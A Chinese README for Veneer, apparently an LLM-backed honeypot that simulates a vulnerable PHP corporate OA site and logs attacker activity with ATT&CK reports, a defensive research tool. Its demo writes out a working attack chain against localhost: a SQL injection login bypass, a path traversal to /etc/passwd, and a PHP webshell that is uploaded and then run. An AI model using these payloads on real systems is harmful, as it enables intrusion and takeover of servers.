# 构建与使用

## 构建

先装 Node.js 22.19 或更新版本。pi 的 SDK 只在 Node.js 与 Bun 中可用，这里使用 Node.js。用 `node -v` 确认终端能找到它，再克隆源码。

```sh
git clone https://github.com/s0lowalker/Veneer.git
cd Veneer
npm install
```

后面的命令都在仓库根目录执行。复制 `.env.example` 为 `.env`，填入 `DEEPSEEK_API_KEY`。`DEEPSEEK_BASE_URL` 与 `DEEPSEEK_MODEL` 默认指向 DeepSeek 官方端点和 `deepseek-flash`；换成其他 OpenAI 兼容端点时改这两项。

## 网关

`npm start` 启动网关，默认监听 `127.0.0.1:8080`，端口由 `config/persona.yaml` 的 `site.port` 决定。网关只绑定回环地址，要对外提供服务时，请在前面放一层反向代理。

首页、`/index.php`、`/robots.txt` 和 404 走模板，不需要模型；请求落到 Agent 路径而缺少 `DEEPSEEK_API_KEY` 时，网关返回 500 兜底页。下面的命令走一遍完整攻击链：SQL 注入绕过登录，登录后上传 webshell，再执行命令。

```sh
curl -i http://127.0.0.1:8080/

curl -i -c /tmp/oa.txt -X POST http://127.0.0.1:8080/login.php \
  --data-urlencode "username=admin' -- " --data-urlencode "password=x"
curl -i -b /tmp/oa.txt http://127.0.0.1:8080/admin/

curl -i "http://127.0.0.1:8080/view.php?page=../../../../etc/passwd"

printf '<?php system($_GET["cmd"]); ?>' > /tmp/shell.php
curl -i -b /tmp/oa.txt -F "file=@/tmp/shell.php" http://127.0.0.1:8080/admin/upload.php
curl -i "http://127.0.0.1:8080/uploads/shell.php?cmd=id"
```

最后一条能命中，是因为上一条已经把文件写进了虚拟文件系统。这个 webshell 对之后的所有访客都可见，和真实服务器一致。`npm run reset` 把世界恢复到 `config/baseline.json`，加 `--all` 会同时清空 JSONL 日志。

一份实测记录，DeepSeek `deepseek-flash`，单机回环，干净世界：

| 步骤 | 状态码 | handledBy | 耗时 |
| --- | --- | --- | --- |
| `GET /` | 200 | template | < 10 ms |
| `POST /login.php`（注入） | 302 | agent | 3.01 s |
| `GET /admin/` | 200 | agent | 0.86 s |
| `GET /view.php?page=../../../../etc/passwd` | 200 | agent | 1.80 s |
| `POST /admin/upload.php` | 200 | agent | 1.54 s |
| `GET /uploads/shell.php?cmd=id` | 200 | agent | 1.23 s |

冷启动后的第一个请求要等整个 pi 会话建起来，最慢；之后是 0.86–2.58 s。静态路径与缓存命中不受影响。

## Agent

每个访客一个 pi 会话，由 `src/session.ts` 装配。装配时关闭了 pi 的全部默认能力：内置工具、扩展自动发现、skills、提示词模板、主题、`AGENTS.md` 等项目上下文文件，以及会话落盘。工作目录是临时空目录，系统提示被强制替换，只注册插件提供的 10 个工具，`tool_call` 钩子对白名单之外的调用直接拦截并终止该轮。

要单独调试提示词，运行 `npm run tui`。它使用独立的数据目录 `data/tui/`，不影响网关的世界状态，可以直接对 Agent 发消息，核对工具调用顺序和响应内容。[系统提示示例](system-prompt.example.md) · [pi 接入笔记](pi-notes.md)

## 配置

`config/persona.yaml` 定义站点指纹、静态路由、交给 Agent 的端点与限额。

```yaml
site:
  name: 企业 OA
  server: Apache/2.4.54 (Debian)
  php_version: "7.4.33"
  port: 8080

static:
  - { path: "/", template: "index.html" }
  - { path: "/index.php", template: "index.html" }
  - { path: "/robots.txt", file: "/var/www/html/robots.txt" }

endpoints:
  - path: /login.php
    method: POST
    vuln: sqli-auth-bypass
    code: /var/www/html/login.php
  - path: /admin/upload.php
    method: POST
    vuln: unrestricted-upload
    requires_login: true

limits:
  max_agent_requests_per_attacker: 200
  agent_timeout_ms: 20000
```

`endpoints[].code` 是虚拟文件系统里的路径，Agent 先读这份 PHP 源码，再决定怎么回应。`vuln` 为 `none` 的端点表示没有可利用行为，系统提示要求 Agent 按真实 PHP 的方式响应，不许凭空发明漏洞。`requires_login` 由网关判定，未登录直接返回 403，不消耗模型调用。

`config/baseline.json` 是世界的初始快照，包含虚拟文件、`users` 表和主机身份。换一种漏洞形态，改这里的 PHP 源码即可。`config/templates/` 存放静态模板，是响应指纹的唯一来源。

## 情报与报告

运行期产物都在 `data/`，该目录不进仓库。`world.json` 是当前世界；`traffic.jsonl` 记录每个请求的方法、路径、query、intent、`handledBy`、状态码和延迟；`intel.jsonl` 记录 Agent 给出的 findings，包含 ATT&CK 技术、阶段和是否 AI Agent 的判断。`handledBy` 区分 `template`、`agent`、`cache`、`fallback`，事后可以分清某条响应由谁产生。

```sh
npm run report
npm run report -- a_1a2b3c4
```

报告写到 `reports/<attackerId>.md`，包含概要、ATT&CK 技术表、请求时序 Mermaid 图，以及该攻击者创建的虚拟文件。

## 开发验证

`npm run typecheck` 做类型检查，`npm test` 跑单元用例，都不需要 API Key。端到端行为用 `npm run replay` 校验，它启动真实网关并调用真实模型，需要 `DEEPSEEK_API_KEY`。用例在 [`test/replay/cases.yaml`](../test/replay/cases.yaml) 中，覆盖静态页与 404、未登录跳转、LFI、登录失败、SQL 注入登录、上传后执行、访客之间不共享登录、缓存命中与 query 变序，以及 query 和上传文件中的提示词注入。

[架构](architecture.md)
